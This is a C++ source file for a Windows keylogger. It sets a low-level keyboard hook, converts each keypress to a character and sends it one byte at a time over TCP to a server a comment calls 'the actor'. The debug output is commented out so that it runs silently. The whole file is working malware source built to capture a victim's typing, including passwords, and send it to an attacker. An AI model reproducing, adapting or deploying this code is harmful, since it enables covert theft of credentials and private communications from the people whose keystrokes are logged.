#include <iostream>
#include <conio.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <memory>
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "Ws2_32.lib")

class KeyLogging {
    private:
    WSADATA wsadata;
    SOCKET client_socket;
    char SERVER_HOST[10] = "127.0.0.1"; //IP Address of the actor 
    int SERVER_PORT = 8888;
    struct sockaddr_in serv_addr;

    static KeyLogging* instance; //To pass members to static functions

    //char letter;
    MSG msg;
    static LRESULT CALLBACK KeyboardDetect(int nCode, WPARAM wParam, LPARAM lParam){
        char letter;
        WCHAR buffer[2];
        BYTE KeyboardState[256];
        int result;
        if(nCode == HC_ACTION && wParam == WM_KEYDOWN){
            KBDLLHOOKSTRUCT* p = (KBDLLHOOKSTRUCT*)lParam;
            GetKeyboardState(KeyboardState);

            if(GetAsyncKeyState(VK_SHIFT) & 0x8000){
                KeyboardState[VK_SHIFT] = 0x80;
            }
            if(GetAsyncKeyState(VK_CAPITAL) & 1){
                KeyboardState[VK_CAPITAL] = 0x01;
            }
            
            result = ToUnicode(p->vkCode, p->scanCode, KeyboardState, buffer, 2, 0);

            if(result > 0){
                letter = (char)buffer[0];
                //std::cout << "Key Pressed" << letter << std::endl;
                send(instance->client_socket, &letter, 1, 0);
            }
        }
        return CallNextHookEx(NULL, nCode, wParam, lParam);
    }
    int SocketInit(){
        client_socket = INVALID_SOCKET;
        int iResult = WSAStartup(MAKEWORD(2, 2), &wsadata);
        if (iResult != 0) {
            fprintf(stderr, "WSAStartup failed: %d\n", iResult);
            return EXIT_FAILURE;
        }
        client_socket = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
        memset(&serv_addr, 0, sizeof(serv_addr));
        serv_addr.sin_family = AF_INET;
        serv_addr.sin_port = htons(8888);

        if (inet_pton(AF_INET, SERVER_HOST, &serv_addr.sin_addr) <= 0) {
            //fprintf(stderr, "\nInvalid address/ Address not supported \n");
            closesocket(client_socket);
            WSACleanup();
            exit(EXIT_FAILURE);
        }

        //printf("[*] Attempting to connect to %s:%d...\n", SERVER_HOST, SERVER_PORT);

        
        if (connect(client_socket, (struct sockaddr *)&serv_addr, sizeof(serv_addr)) == SOCKET_ERROR) {
            //fprintf(stderr, "ERROR connecting (Winsock Error: %d)\n", WSAGetLastError());
            closesocket(client_socket);
            WSACleanup();
            exit(EXIT_FAILURE);
        }

        //printf("CONNECTED :SPEAK:");
        return 1;
    }
    public:
    KeyLogging() {
        instance = this;
        SocketInit();
        //std::cout << "KeyLogging initialized." << std::endl;
        HHOOK hook = SetWindowsHookEx(
            WH_KEYBOARD_LL,
            KeyboardDetect,
            NULL,
            0
        );
        while(GetMessage(&msg, NULL, 0, 0)){
            TranslateMessage(&msg);
            DispatchMessage(&msg);
        }
        UnhookWindowsHookEx(hook);
    }
    ~KeyLogging(){
        closesocket(client_socket);
        WSACleanup();

        delete instance;
        instance = nullptr;
    }
};

KeyLogging* KeyLogging::instance = nullptr;

int main() {
    KeyLogging k;
    return 0;
}